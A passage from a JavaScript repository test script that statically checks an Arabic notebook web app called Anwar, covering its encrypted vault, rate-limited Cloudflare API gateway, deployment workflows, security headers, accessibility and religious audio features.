const paletteCycleCode=appCore.slice(paletteCycleStart,paletteCycleEnd);
ok(paletteCycleStart>=0 && paletteCycleCode.includes("S.palette=palettes[(index+1+palettes.length)%palettes.length][0]") && !paletteCycleCode.includes("panel.classList.toggle('open')") && appSource.includes("#palettePanel{display:none!important}"),'palette icon cycles colors directly without opening the former popup');

ok(/<script src="\.\/toolbar-back-navigation\.js\?v=\d{8}(?:-\d+)?" defer><\/script>/.test(appSource),'contextual back-navigation helper is loaded with a dated cache key');
ok(/<script src="\.\/api-gateway-config\.js\?v=\d{8}(?:-\d+)?"><\/script>/.test(appSource),'optional API gateway configuration loads before app interaction with a dated cache key');
ok(apiGatewayConfig.includes('globalThis.ANWAR_API_GATEWAY_BASE = \"https://anwar-api-gateway.byan80543.workers.dev\";'),'production app uses the exact deployed Anwar API gateway origin');
ok(!appSource.includes('https://*.workers.dev') && apiGatewayWorker.includes('export class IpRateLimiter'),'the optional API gateway retains its rate-limited implementation without a broad wildcard CSP exception');
ok(apiGatewayWorker.includes('CF-Connecting-IP') && apiGatewayWorker.includes('idFromName("anwar-api-gateway-global-rate-limiter")') && apiGatewayWorker.includes('Retry-After'),'API gateway applies global and per-IP limits in one Durable Object call');
ok(apiGatewayWorker.includes('IP_HASH_SECRET') && apiGatewayWorker.includes('name: "HMAC"'),'IP rate-limit keys use a Cloudflare-only HMAC secret instead of storing raw IP addresses');
ok(apiGatewayWorker.includes('total: { limit: 50') && apiGatewayWorker.includes('client: { limit: 30'),'gateway stays within its daily free-tier accepted-request budget and per-IP ceiling');
ok(apiGatewayWorker.includes('SELECT data FROM rate_state WHERE id = 1') && apiGatewayWorker.includes('UPDATE rate_state SET data = ? WHERE id = 1'),'rate limiter persists all counters in one atomic SQLite row update per accepted request');
ok(apiGatewayWorker.includes('env.EDGE_LIMITER.limit') && apiGatewayWorker.includes('edgeDecision.success'),'gateway applies an edge rate check before the strict global Durable Object check');
ok(
 apiGatewayDeployWorkflow.includes('workflow_dispatch:') &&
 apiGatewayDeployWorkflow.includes("github.repository == 'byan80543-tech/mofakira-anouar'") &&
 apiGatewayDeployWorkflow.includes("github.ref == 'refs/heads/main'") &&
 apiGatewayDeployWorkflow.includes('persist-credentials: false') &&
 apiGatewayDeployWorkflow.includes('uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1') &&
 apiGatewayDeployWorkflow.includes('npx --yes wrangler@4.164.0 deploy') &&
 apiGatewayDeployWorkflow.includes('chmod 600 "$RUNNER_TEMP/anwar-api-gateway-secrets.json"') &&
 apiGatewayDeployWorkflow.includes('if: always()'),
 'Cloudflare Worker deployment is manual, main-only, uses immutable checkout and pinned Wrangler, and protects its temporary secret file'
);
ok(apiGatewayDeployWorkflow.includes('CLOUDFLARE_API_TOKEN') && apiGatewayDeployWorkflow.includes('CLOUDFLARE_ACCOUNT_ID') && apiGatewayDeployWorkflow.includes('IP_HASH_SECRET'),'deployment reads Cloudflare credentials and HMAC key only from repository secrets');

ok(apiGatewayWorker.includes('ALLOWED_COUNTRY_CODES') && !apiGatewayWorker.includes('searchParams.get("url")'),'API gateway restricts country parameters and does not expose an open URL proxy');
ok(!apiGatewayWorker.includes('TRANSCRIPTION_MODEL') && !apiGatewayWorker.includes('/v1/transcribe') && !apiGatewayWorker.includes('env.AI.run') && !apiGatewayWrangler.includes('[ai]'),'API gateway no longer exposes an audio transcription route or binds Workers AI');
ok(!apiGatewayWorker.includes('transcribe-global') && !apiGatewayWorker.includes('RATE_POLICIES.transcribe') && !apiGatewayReadme.includes('/v1/youtube-transcript'),'retired audio/YouTube transcription routes and their dedicated quotas are absent from the active gateway');
ok(apiGatewayWorker.includes('!allowedOrigins.includes(origin)') && apiGatewayWorker.includes('ALLOWED_ORIGINS'),'API gateway reflects CORS only for exact configured production origins');

ok(/<script src="\.\/click-guard\.js\?v=\d{8}(?:-\d+)?" defer><\/script>/.test(appSource),'click-burst guard is loaded as a versioned same-origin deferred script');
ok(fs.readFileSync(path.join(root,'service-worker.js'),'utf8').includes("'./click-guard.js'"),'service worker precaches the click-burst guard for offline use');
ok(clickGuard.includes("doc.addEventListener('click',handleClick,true)") && clickGuard.includes('MAX_CLICKS=10') && clickGuard.includes('WINDOW_MS=2000') && clickGuard.includes('COOLDOWN_MS=5000'),'click guard enforces the 10-click rolling-window limit and five-second cooldown');
try{new vm.Script(clickGuard,{filename:'click-guard.js'});ok(true,'click-burst guard JavaScript syntax is valid')}catch(error){failures.push('click-guard.js: '+error.message)}


ok(appSource.includes('id="anwar-wordmark-legibility-v1"') && appSource.includes("font-family:'Cairo',Tahoma,sans-serif!important") && appSource.includes('font-weight:700!important'),'brand wordmark uses a clear bold Arabic sans-serif face');
const mobileStyleStart=html.indexOf('<style id="anwar-mobile-toolbar-fix">');
const contextualStyleStart=html.indexOf('<style id="anwar-contextual-back-and-brand-v2">',mobileStyleStart);
const mobileStyleRegion=html.slice(mobileStyleStart,contextualStyleStart);
const mobileStyleClose=mobileStyleRegion.indexOf('</style>');
const lockStyleOpen=mobileStyleRegion.indexOf('<style id="vault-lock-toolbar-position-v1">');
ok(mobileStyleClose>0 && lockStyleOpen>mobileStyleClose && mobileStyleRegion.slice(lockStyleOpen).includes('</style>'),'mobile toolbar style blocks are properly closed and not nested');
const headerToolbarStart=html.indexOf('<div class="tb">');
const headerToolbarEnd=html.indexOf('</div>',headerToolbarStart);
const headerToolbar=html.slice(headerToolbarStart,headerToolbarEnd);
const toolsLabelIndex=html.indexOf('<small>أدوات أنوار</small>');
const toolsGroupStart=html.lastIndexOf('<div class="g"><div>',toolsLabelIndex);
const toolsGroupEnd=html.indexOf('</div><small>أدوات أنوار</small>',toolsGroupStart);
const backupButtonIndex=html.indexOf('id="bkp"',toolsGroupStart);
ok(headerToolbarStart>=0 && headerToolbarEnd>headerToolbarStart && !headerToolbar.includes('id="bkp"') && backupButtonIndex>toolsGroupStart && backupButtonIndex<toolsGroupEnd,'encrypted backup icon is removed from the top bar and placed inside the Anwar tools group');
ok(appSource.includes('id="bkp"') && appSource.includes('class="b bkp-tool"') && appSource.includes('aria-label="إنشاء وتنزيل نسخة إنقاذ مشفرة"') && appSource.includes('title="تنزيل نسخة إنقاذ مشفرة بضغطة واحدة"') && appSource.includes('<span>نسخة إنقاذ</span>') && appSource.includes("else if(id==='bkp'){downloadRescueBackup()}") && appSource.includes('async function downloadRescueBackup()') && appSource.includes('AnwarVaultCrypto.encryptWithKey(vaultKey,vaultTemplate,plaintext)') && appSource.includes('AnwarVaultCrypto.decryptWithKey(vaultKey,envelope)'), 'in-content rescue backup button keeps its accessible label, click action and encrypt-then-verify flow');
const iconPolishStart=html.indexOf('<style id="toolbar-icon-polish-v1">');
const iconPolishEnd=html.indexOf('</style>',iconPolishStart);
const iconPolish=html.slice(iconPolishStart,iconPolishEnd);
ok(iconPolish.includes('.tb #vaultLockBtn') && !iconPolish.includes('#bkp'),'top toolbar icon polish includes the lock and excludes the relocated backup control');
ok(appSource.includes('#rib .bkp-tool svg') && appSource.includes('#rib .bkp-tool:focus-visible'),'relocated backup control has a consistent in-panel icon and keyboard focus treatment');
const accessibleControlIds=['prn','pdf','vs','fo','ip','pn','cy','hist','dl'];
ok(accessibleControlIds.every(id=>htmlAudit.elements.some(element=>element.attrs.id===id&&(element.attrs['aria-label']||element.attrs.title))),'editor action icons have readable accessible names or titles');
ok(toolbarBackNavigation.includes("paletteButton.setAttribute('aria-expanded'") && toolbarBackNavigation.includes("radioButton.setAttribute('aria-pressed'") && toolbarBackNavigation.includes('إيقاف إذاعة القرآن مؤقتًا'),'toolbar controls keep palette and Quran playback states accessible');

try{new vm.Script(toolbarBackNavigation,{filename:'toolbar-back-navigation.js'});ok(true,'contextual back-navigation helper JavaScript syntax is valid')}catch(error){failures.push('toolbar-back-navigation.js: '+error.message)}
ok(appSource.includes('const VAULT_IDLE_LOCK_MS=5*60*1000;') && appSource.includes('function armVaultIdleTimer()') && appSource.includes('function recordVaultActivity(event)') && appSource.includes('document.addEventListener(eventName,recordVaultActivity,true)') && appSource.includes('function enforceVaultIdleLock()'), 'vault auto-locks after five minutes of inactivity while retaining trusted activity tracking and manual locking');
ok(appSource.includes("VAULT_MODE_KEY='anwar_vault_mode_v1'") && appSource.includes("localStorage.setItem(VAULT_MODE_KEY,'encrypted')"),'vault mode metadata records only a verified encrypted state');
ok(/async function bootVault\(\)[\s\S]*?showVaultGate\('setup','التشفير الشامل مطلوب/.test(appSource),'first launch and legacy plaintext data require mandatory encrypted setup before private access');
ok(/if\(mode==='encrypted'&&savedVault===null&&savedBackup===null\)/.test(appSource),'a missing encrypted vault blocks startup instead of opening empty or plaintext content');
ok(appSource.includes('savedVault=await AnwarVaultStorage.get(VAULT_STORAGE_KEY)') && appSource.includes('if(savedVault!==null||savedBackup!==null)'), 'a tampered plaintext mode marker cannot hide or overwrite an existing encrypted vault');
ok(/function persistPlainSnapshot\(\)\s*\{\s*throw new Error\('الحفظ دون تشفير معطّل/.test(appSource),'the legacy plaintext snapshot writer is permanently disabled');
ok(/function save\(\)\s*\{[\s\S]*?if\(!vaultKey\|\|!vaultTemplate\)/.test(appSource),'private saves are blocked unless an active encrypted vault key and template exist');
ok(appSource.includes("if(disableEncryption)disableEncryption.hidden=true") && appSource.includes("if(cancelSetup)cancelSetup.hidden=true"),'the UI permanently hides plaintext continuation and encryption-disable actions');
ok(/function beginVaultDisableEncryption\(\)[\s\S]*?التشفير الشامل إلزامي/.test(appSource),'the legacy disable-encryption action cannot downgrade the vault to plaintext');
ok(/async function cancelVaultSetup\(\)[\s\S]*?يجب إكمال إعداد التشفير/.test(appSource),'mandatory encryption setup cannot be cancelled to enter plaintext mode');
ok(appSource.includes("if(vaultGateMode==='setup')return;"),'the mandatory setup gate cannot be dismissed');

ok(/function save\(\)\s*\{[\s\S]*?persistVaultSnapshot\(snapshot\)/.test(appSource) && /async function persistVaultSnapshot\(plaintext,options=\{\}\)\s*\{[\s\S]*?AnwarVaultCrypto\.encryptWithKey/.test(appSource),'notebook saves queue snapshots through encrypted vault persistence');
ok(appSource.includes('snapshot.notes.length>2500') && appSource.includes('snapshot.notes.some(noteContentTooLarge)') && appSource.includes('parsed.notes.some(noteContentTooLarge)') && appSource.includes('function noteContentTooLarge(note)'),'startup restore and encrypted saves share the same safe legacy-note size guard');
ok(appSource.includes("if(S.notes.length>=2500){toast("),'the UI blocks creation beyond the restore-supported 2500-note limit');
ok(vaultCrypto.includes("CIPHER='AES-256-GCM'") && vaultCrypto.includes("ITERATIONS=600000"),'vault helper pins AES-GCM and the approved PBKDF2 work factor');
ok(appSource.includes('vault-device-unlock.js') && appSource.includes('id="vaultDeviceUnlock"') && appSource.includes('id="vaultDeviceSetupDialog"'),'platform-authenticator quick unlock is wired into the encrypted vault gate');
ok(vaultDeviceUnlock.includes("HKDF") && vaultDeviceUnlock.includes("AES-GCM") && vaultDeviceUnlock.includes("extensions:{prf:{eval:{first:salt}}}"),'device helper derives an authenticated wrapping key from the WebAuthn PRF extension');
ok(vaultDeviceUnlock.includes("userVerification:'required'") && vaultDeviceUnlock.includes("authenticatorAttachment:'platform'"),'device helper requires platform user verification');
ok(fs.readFileSync(path.join(root,'service-worker.js'),'utf8').includes("'./vault-device-unlock.js'"),'service worker precaches the device unlock helper for offline startup');
try{new vm.Script(vaultDeviceUnlock,{filename:'vault-device-unlock.js'});ok(true,'device unlock helper JavaScript syntax is valid')}catch(error){failures.push('vault-device-unlock.js: '+error.message)}

try{new vm.Script(vaultCrypto,{filename:'vault-crypto.js'});ok(true,'vault cryptography helper JavaScript syntax is valid')}catch(error){failures.push('vault-crypto.js: '+error.message)}

const iconSizes=new Set((manifest.icons??[]).flatMap(icon=>String(icon.sizes??'').split(/\s+/)));
ok(iconSizes.has('192x192'),'manifest declares a 192x192 PWA icon');
ok(iconSizes.has('512x512'),'manifest declares a 512x512 PWA icon');
for(const icon of manifest.icons??[]){
  const iconPath=String(icon.src??'').split('?')[0];
  ok(!!iconPath&&fs.existsSync(path.join(root,iconPath)),`manifest icon exists: ${iconPath}`);
}

const duplicateIds=htmlAudit.ids.filter((id,i)=>htmlAudit.ids.indexOf(id)!==i);
ok(duplicateIds.length===0,'HTML IDs are unique');

const inlineScripts=htmlAudit.inline_scripts;
const scriptCount=inlineScripts.length;
for(let i=0;i<inlineScripts.length;i++){
  try{new vm.Script(inlineScripts[i],{filename:`inline-script-${i+1}.js`})}
  catch(error){failures.push(`inline script ${i+1}: ${error.message}`)}
}
ok(scriptCount===0,'application HTML contains no inline JavaScript');
try{new vm.Script(appCore,{filename:'app-core.js'});ok(true,'extracted application bundle syntax is valid')}catch(error){failures.push('app-core.js: '+error.message+' '+String(error.stack||'').split('\\n').slice(0,3).join(' '))}
ok(appCore.includes('const LIST_PAGE_SIZE=50;') && appCore.includes('listRenderLimit+=LIST_PAGE_SIZE') && appCore.includes('archiveRenderLimit+=LIST_PAGE_SIZE'),'main list and archive use progressive 50-item rendering');
ok(iconGenerator.includes("ImageFilter.UnsharpMask") && iconGenerator.includes("radius=0.7, percent=125, threshold=2"),'192px launcher icon receives a controlled sharpening pass after downsampling');
ok(appSource.includes("icon-192.png") && appSource.includes("type:'image/png'"),'media artwork uses the crisp PNG icon instead of the compressed JPEG');
ok(appSource.includes("function scheduleRadioWarmup()") && appSource.includes("scheduleRadioWarmup();\n   if(!reciterUiReady)") && !appSource.includes(" scheduleRadioWarmup();\n rb.addEventListener"),'radio metadata warmup starts only after the visitor opens the radio panel');
ok(appSource.includes("setTimeout(()=>renderList(true),90)") && appSource.includes("setTimeout(()=>renderArchive(true),120)"),'note and archive searches are lightly debounced to reduce repeated rendering');
ok(appSource.includes("const matching=q?candidates.filter(n=>") && appSource.includes("matching.slice(0,listRenderLimit)"),'main note search uses bounded list rendering and only extracts text when searching');ok(appSource.includes("function openSafeBlobTab(url){") && appSource.includes("try{opened.opener=null}catch(error){}") && !appSource.includes("window.open(url,'_blank','noopener')"),'blob documents use a safe popup flow without a null-return false negative');
const socialFunction=fs.readFileSync(path.join(root,'functions/index.js'),'utf8');
ok(socialFunction.includes(".on('meta[property=\"og:title\"]'") && socialFunction.includes('head.onEndTag(endTag =>') && socialFunction.includes('endTag.before(SOCIAL_META, { html: true })'),'Cloudflare social metadata is injected only when a page has no Open Graph title');
const qualityWorkflow=fs.readFileSync(path.join(root,'.github/workflows/quality.yml'),'utf8');
ok(qualityWorkflow.includes('wrangler@4.164.0') && !qualityWorkflow.includes('wrangler@latest'),'quality dry-run pins the Wrangler version used by deployment');
ok(appSource.includes("content-visibility:auto;contain-intrinsic-size:auto 76px"),'off-screen note cards skip unnecessary painting');
const appCorePreload=htmlAudit.preload_scripts.find(href=>href.includes('app-core.js?v='));
const appCoreScript=htmlAudit.script_sources.find(src=>src.includes('app-core.js?v='));
ok(!!appCorePreload && !!appCoreScript && appCorePreload===appCoreScript && appCore.length>200000,'main application bundle is externally loaded and preload/script cache versions match');
const toolCenterIds=[...toolCenterSource.matchAll(/\{id:'([a-z][a-z0-9-]*)',name:/g)].map(match=>match[1]);
const toolCenterCategoryBlock=toolCenterSource.match(/const CATEGORIES=\[([\s\S]*?)\];/);
const toolCenterCategoryCount=toolCenterCategoryBlock?[...toolCenterCategoryBlock[1].matchAll(/\{id:'/g)].length:0;
const toolCenterExternalUrls=[...toolCenterSource.matchAll(/mode:'external',url:'(https:\/\/[^']+)'/g)].map(match=>match[1]);
ok(toolCenterIds.length>=70 && new Set(toolCenterIds).size===toolCenterIds.length,'Anwar Tool Center contains at least 70 uniquely identified internal tools');
ok(toolCenterCategoryCount>=10 && !toolCenterSource.includes("id:'external'"),'Anwar Tool Center exposes broad internal-only subject categories with no external category');
ok(toolCenterSource.includes("function processText(id,value)") && toolCenterSource.includes("function showUnitConverter()") && toolCenterSource.includes("function showPassword()") && toolCenterSource.includes("function showHash()") && toolCenterSource.includes("function showDrawing()") && toolCenterSource.includes("function showTableBuilder()") && toolCenterSource.includes("function showFormatPanel()") && toolCenterSource.includes("function showSearchReplace()") && toolCenterSource.includes("function applyEditorCommand"),'local text, conversion, privacy, Word-style formatting, editable tables and document tools have dedicated implementations');
ok(toolCenterSource.includes('function decodeHtmlEntities(value)') && !toolCenterSource.includes('area.innerHTML=text'),'HTML entity decoding uses a bounded text-only decoder without assigning user text to an HTML parsing sink');
ok(toolCenterExternalUrls.length===0 && !toolCenterSource.includes("mode:'external'") && !toolCenterSource.includes('function openExternal'),'Anwar Tool Center contains no external website entries or outbound service opener');
ok(toolCenterSource.includes("tool.mode==='extension'") && toolCenterSource.includes('function registerPack(pack)') && toolCenterSource.includes('registerPack'), 'the tool encyclopedia supports validated additive tool packs without changing the writing editor');
ok(!['✧','❖','✦','۞','✪','✯','✰'].some(mark=>toolCenterSource.includes(mark)),'Anwar Tool Center catalog and symbol picker contain no decorative star or sparkle emblems');
const toolCenterMarkupStart=html.indexOf('<section id="anwarToolCenter"');
const toolCenterMarkup=toolCenterMarkupStart>=0?html.slice(toolCenterMarkupStart,toolCenterMarkupStart+1800):'';
ok(toolCenterMarkup.includes('id="anwarToolCatalogCount"') && toolCenterMarkup.includes('الأدوات هنا داخلية') && !toolCenterMarkup.includes('الخدمات الخارجية') && !toolCenterMarkup.includes('✧'),'tool center markup reports its catalog count, explains local-only processing and avoids external services or star-shaped decoration');
ok(html.includes('app-core.js?v=20261216-57') && html.includes('editor-dom-sanitizer.js?v=20261206-1') && html.includes('anwar-tool-center.js?v=20261213-2') && html.includes('anwar-tool-center.css?v=20261211-1'),'tool center, sanitizer and app-core references use refreshed cache keys');
ok(/const CACHE_NAME='anwar-shell-[0-9]{4}-[0-9]{2}-[0-9]{2}-v[0-9]+';/.test(serviceWorker) && serviceWorker.includes("'./editor-dom-sanitizer.js'") && serviceWorker.includes("'./anwar-tool-center.js?v=20261213-2'") && serviceWorker.includes("'./prosody/'") && serviceWorker.includes("'./anwar-tool-center.css?v=20261211-1'") && serviceWorker.includes("'./prosody/anwar-prosody-learning.js'") && serviceWorker.includes("'./prosody/anwar-prosody-runtime-learning.js'") && serviceWorker.includes("'./prosody/anwar-prosody-mentor.js'") && serviceWorker.includes("'./prosody/anwar-prosody-study-ledger.js'"),'versioned offline shell precaches the runtime learning bridge, mentor and source-study ledger modules with the existing sanitizer and tool center assets');
ok(/toolCenter:Array\.isArray\(source\.toolCenter\)[\s\S]{0,200}\.slice\(0,500\)/.test(appCore),'encrypted private preferences allow a large expandable set of selected tools');
const toolCenterLauncher=html.indexOf('id="anwarToolCenterOpen"');
const vaultLockButton=html.indexOf('id="vaultLockBtn"');
const editorArea=html.indexOf('<section id="area">');
const editorPage=html.indexOf('<div id="pg" contenteditable="true"');
const topToolbar=html.slice(html.indexOf('<div class="tb">'),html.indexOf('<div id="palettePanel"'));
const lockOpening=topToolbar.lastIndexOf('<button',topToolbar.indexOf('id="vaultLockBtn"'));
const lockClosing=topToolbar.indexOf('</button>',topToolbar.indexOf('id="vaultLockBtn"'));
const launcherOpening=topToolbar.lastIndexOf('<button',topToolbar.indexOf('id="anwarToolCenterOpen"'));
const launcherBesideLock=lockOpening>=0 && lockClosing>=0 && launcherOpening>lockOpening
  && topToolbar.slice(lockClosing+'</button>'.length,launcherOpening).trim()==='';
ok(toolCenterLauncher>0 && vaultLockButton>0 && topToolbar.includes('id="anwarToolCenterOpen"') && launcherBesideLock && !html.slice(editorArea,editorPage).includes('anwarToolCenterOpen'),'tool center launcher sits beside the vault lock in the top navigation and is absent from the writing canvas');
ok(toolCenterSource.includes("function restoreEditorSelection()") && toolCenterSource.includes("function tableAtSelection()") && toolCenterSource.includes("function manageSelectedTable(action)") && toolCenterSource.includes("function applyLineSpacing(value)"),'document tools restore the editor caret and operate on selected paragraphs and tables');
ok(editorDomSanitizer.includes("'TABLE', 'THEAD', 'TBODY', 'TFOOT'") && editorDomSanitizer.includes("'TR', 'TH', 'TD', 'CAPTION'") && appCore.includes("'TABLE','THEAD','TBODY','TFOOT','TR','TH','TD','CAPTION'"),'safe native tables survive live and saved-note sanitization');
ok(!html.includes('id="transcriptTool"') && !html.includes('id="transcriptAudioFile"') && !html.includes('id="transcriptGenerate"') && !html.includes('anwar-transcript-editor-v1') && !appCore.includes('async function transcribeAudioFile()') && !appCore.includes('function parseCaptionFile') && !appCore.includes('function formatTranscriptText'),'the audio-to-text panel, caption importer and transcript editor have been removed from the active notebook');
ok(appCore.includes('function transcriptWordTableXml') && appCore.includes('note.transcriptRows'),'legacy transcript tables remain exportable from previously saved notes');
ok(html.includes('id="tasbihVoice"') && !html.includes('id="tasbihVoiceTranscript"') && !html.includes('anwar-tasbih-transcript') && !html.includes('id="sp"') && !appCore.includes("else if(id==='sp')togglePoetryDictation()") && !html.includes('id="speakRead"'), 'tasbih voice counting has no transcript UI and writing tools contain no microphone or spoken-reading controls');
ok(appSource.includes("backdrop-filter:none;-webkit-backdrop-filter:none"),'vault startup overlay avoids an expensive full-screen blur');


try{new vm.Script(prayerTimes,{filename:'prayer-times.js'});ok(true,'prayer-times controller JavaScript syntax is valid')}catch(error){failures.push('prayer-times.js: '+error.message)}
ok(html.includes('id="anwarServiceHome"') && ['adhan','quran','radio','lessons'].every(service=>html.includes('data-anwar-service="'+service+'"')) && html.includes('id="anwarQuranPage"') && html.includes('id="anwarRadioPage"') && html.includes('id="anwarLessonsPage"'),'service dashboard exposes separate prayer, Quran, live radio and lesson sections');
ok(prayerTimes.includes("document.getElementById('anwarPrayerMount')") && prayerTimes.includes('prayerMount.append(card)'),'prayer times retain their original card and mount it in the dashboard home');
ok(appCore.includes('Anwar service dashboard') && appCore.includes('function returnToServiceHome()') && appCore.includes('function handleServicePopState(event)') && appCore.includes('SERVICE_HISTORY_KEY') && appCore.includes("button.dataset.anwarService"),'service dashboard keeps a hierarchical in-app and browser history for religious sections');
ok(toolbarBackNavigation.includes("document.querySelector('#rd .anwar-service-page:not([hidden])')") && toolbarBackNavigation.includes('cancelEdit.click()') && toolbarBackNavigation.includes("servicePage.querySelector('[data-anwar-service-back]')") && toolbarBackNavigation.includes("byId('liveStationModal')") && toolbarBackNavigation.includes('prayerSettings.open = false'),'toolbar back unwinds nested religious controls before leaving the service dashboard');
ok(html.includes('class="morocco-flag-icon"') && (html.match(/class="morocco-flag-icon"/g)||[]).length===2 && !html.includes('owner-pen-icon') && html.includes('fill="#c1272d"') && html.includes('stroke="#006233"'),'the ownership shortcut and panel use the Moroccan flag disk');
const ownerStyleStart=html.lastIndexOf('/* قرص الملكية المغربي: العلم نفسه هو الأيقونة');
const ownerStyleEnd=html.indexOf('</style>',ownerStyleStart);
const ownerFinalCss=html.slice(ownerStyleStart,ownerStyleEnd);
ok(ownerStyleStart>=0 && ownerFinalCss.includes('padding:0!important') && ownerFinalCss.includes('border:0!important') && ownerFinalCss.includes('background:transparent!important') && ownerFinalCss.includes('width:34px!important;height:34px!important') && ownerFinalCss.includes('transform:none!important') && !ownerFinalCss.includes('rotate('),'the last ownership CSS rule removes the extra blue circle and keeps the flag centered at full size');
ok(html.includes('class="protective-page-title">أذكار التحصين</h2>') && !html.includes('id="morningTab"') && !html.includes('id="eveningTab"') && !html.includes('id="protectionTab"'),'the adhkar screen is a single unified protection page without duplicate period tabs');
ok(appCore.includes("window.AnwarRenderAdhkar('protection')") && appCore.includes('window.AnwarRenderAdhkar=function(){return renderProtectiveAdhkar();}'),'the adhkar card opens the personal editor');
ok(html.includes('id="reciterGrid"') && html.includes('id="surahPickerButton"') && html.includes('id="liveRadioPlay"') && html.includes('id="lessonHub"') && html.includes('id="lessonPlay"'),'original Quran reader, live-radio and lesson playback controls remain present');
 ok(appCore.includes('let reciterDisplayLimit=72,reciterUiReady=false;') && appCore.includes("$('rq').addEventListener('input',()=>{reciterDisplayLimit=72;fill()})") && appCore.includes("$('reciterMore').addEventListener('click',()=>{reciterDisplayLimit+=36;fill()})"),'Quran reciter catalog initially renders 72 entries like the reference and expands by 36 entries on demand');
ok(html.includes('id="rb" class="radio-toolbar-toggle"') && html.includes('<svg class="radio-toolbar-icon"') && appCore.includes("rb.setAttribute('aria-pressed',String(on))") && !appCore.includes('rb.textContent='),'home radio toggle keeps its inline radio icon and updates playback state without replacing the SVG');
ok(html.includes('.reciter-play::before,#lessonPlay::before') && !html.includes('.reciter-play::before::before') && !html.includes('.reciter-play[data-playing="true"]::before[data-playing="true"]::before') && appCore.includes('pp.dataset.playing=String(on)'),'reciter and central Quran playback icons use valid selectors and reflect the playing state');


ok(appCore.includes("sectionTitles.find(title=>title.textContent.includes('القرآن الكريم'))") && appCore.includes("sectionTitles.find(title=>title.textContent.includes('الإذاعات المباشرة'))"),'radio and Quran headings are selected by their own labels rather than DOM order');
ok(html.includes('id="liveRadioStatus"') && /id="liveStationPicker"[^>]*aria-haspopup="dialog"/.test(html) && appCore.includes("const stationModal=$('liveStationModal')") && /<select id="rl"[^>]*hidden/.test(html) && html.includes('تشغيل المحطة المختارة'),'live-radio page exposes the custom accessible tulip-card station picker and playback status');
ok(appCore.includes('const stations=[],seen=new Set()') && appCore.includes('stations.push({name:') && appCore.includes('select.replaceChildren(fragment)') && appCore.includes("safeHttpsURL(item&&item.url)") && appCore.includes('if(select.value)return Promise.resolve(select.options.length)'),'live-radio catalogue preserves every unique safe station and does not mistake its placeholder for loaded data');
ok(appCore.includes("activePlaybackKind==='live'&&!au.paused") && appCore.includes('إيقاف البث مؤقتًا') && appCore.includes('متابعة البث'),'live-radio selection, pause and resume are handled without interrupting Quran-reader state');
ok(!html.includes('id="anwarCountryReaders"') && !html.includes('id="reciterCountry"') && !html.includes('id="reciterCountryModal"') && !html.includes('id="countryRandomPlay"') && !appCore.includes('countryDirectory') && !appCore.includes('countrySelect'),'the Quran section no longer contains the redundant country directory, modal, selector or random-reciter path');


ok(prayerTimes.includes("launcher.setAttribute('aria-expanded',String(details.open))") && appCore.includes("button.setAttribute('aria-expanded',String(Boolean(settings&&settings.open)))"),'Adhan tile exposes the expanded state of its actual settings disclosure');

const deployWorkflow=fs.readFileSync(path.join(root,'.github/workflows/deploy-cloudflare-pages.yml'),'utf8');
const pagesBuildScript=fs.readFileSync(path.join(root,'scripts/build-cloudflare-pages.sh'),'utf8');
const securityHeaders=fs.readFileSync(path.join(root,'_headers'),'utf8');
ok(pagesBuildScript.includes('cp _headers "$DEST/_headers"'),'Cloudflare Pages build places _headers at the deployment output root');
ok(pagesBuildScript.includes('test -s "$DEST/_headers"') && pagesBuildScript.includes('grep -q "frame-ancestors \'none\'" "$DEST/_headers"') && pagesBuildScript.includes('grep -q "Strict-Transport-Security: max-age=31536000" "$DEST/_headers"'),'build fails closed if root security headers or scoped HSTS settings are missing');
ok(!pagesBuildScript.includes('cp _headers "$DEST/mofakira-anouar/_headers"'),'security headers are not misplaced inside the nested PWA directory');
ok(pagesBuildScript.includes('.github/*') && pagesBuildScript.includes('workers/*') && pagesBuildScript.includes('functions/*') && pagesBuildScript.includes('scripts/*') && pagesBuildScript.includes('android/*'),'public Pages artifact excludes repository automation, backend source and native project sources');
ok(deployWorkflow.includes('workflow_run:') && deployWorkflow.includes('Quality checks') && deployWorkflow.includes("github.event.workflow_run.conclusion == 'success'"),'automatic Pages release verification waits for a successful Quality checks run');
ok(deployWorkflow.includes('github.event.workflow_run.head_sha') && deployWorkflow.includes('scripts/build-cloudflare-pages.sh') && deployWorkflow.includes('scripts/verify-cloudflare-pages-release.mjs'),'Pages verifies the exact commit and its deployed static assets');

ok(securityHeaders.includes("frame-ancestors 'none'") && securityHeaders.includes('X-Frame-Options: DENY'),'HTTP headers prevent cross-origin framing');
ok(securityHeaders.includes('X-Content-Type-Options: nosniff') && securityHeaders.includes('Referrer-Policy: strict-origin-when-cross-origin'),'HTTP headers set MIME-sniffing and referrer protections');
ok(securityHeaders.includes('Permissions-Policy: camera=(), geolocation=(), microphone=(self)'),'HTTP Permissions-Policy disables unused camera and location access');
ok(securityHeaders.includes('Strict-Transport-Security: max-age=31536000') && !securityHeaders.includes('includeSubDomains') && !securityHeaders.includes('preload'),'HTTP headers enable host-scoped HSTS without imposing it on unreviewed subdomains');
const expectedScriptSrc="'self' blob: 'wasm-unsafe-eval' 'sha512-BNaRQnYJYiPSqHHDb58B0yaPfCu+Wgds8Gp/gU33kqBtgNS4tSPHuGibyoeqMV/TJlSKda6FXzoEyYGjTe+vXA==' 'sha512-CNgIRecGo7nphbeZ04Sc13ka07paqdeTu0WR1IM4kNcpmBAUSHSQX0FslNhTDadL4O5SAGapGt4FodqL8My0mA=='";
const scriptSrcHeader=securityHeaders.match(/(?:^|\s)script-src ([^;]+)/);
ok(securityHeaders.includes("Content-Security-Policy:") && scriptSrcHeader?.[1]===expectedScriptSrc && securityHeaders.includes('upgrade-insecure-requests'),'HTTP CSP response header pins both required external scripts by exact SRI hashes; detailed parity is checked by test-csp.mjs');

if(failures.length){
  console.error('\nValidation failed:');
  for(const failure of failures)console.error('-',failure);
  process.exitCode=1;
}else console.log('All repository static checks passed.');
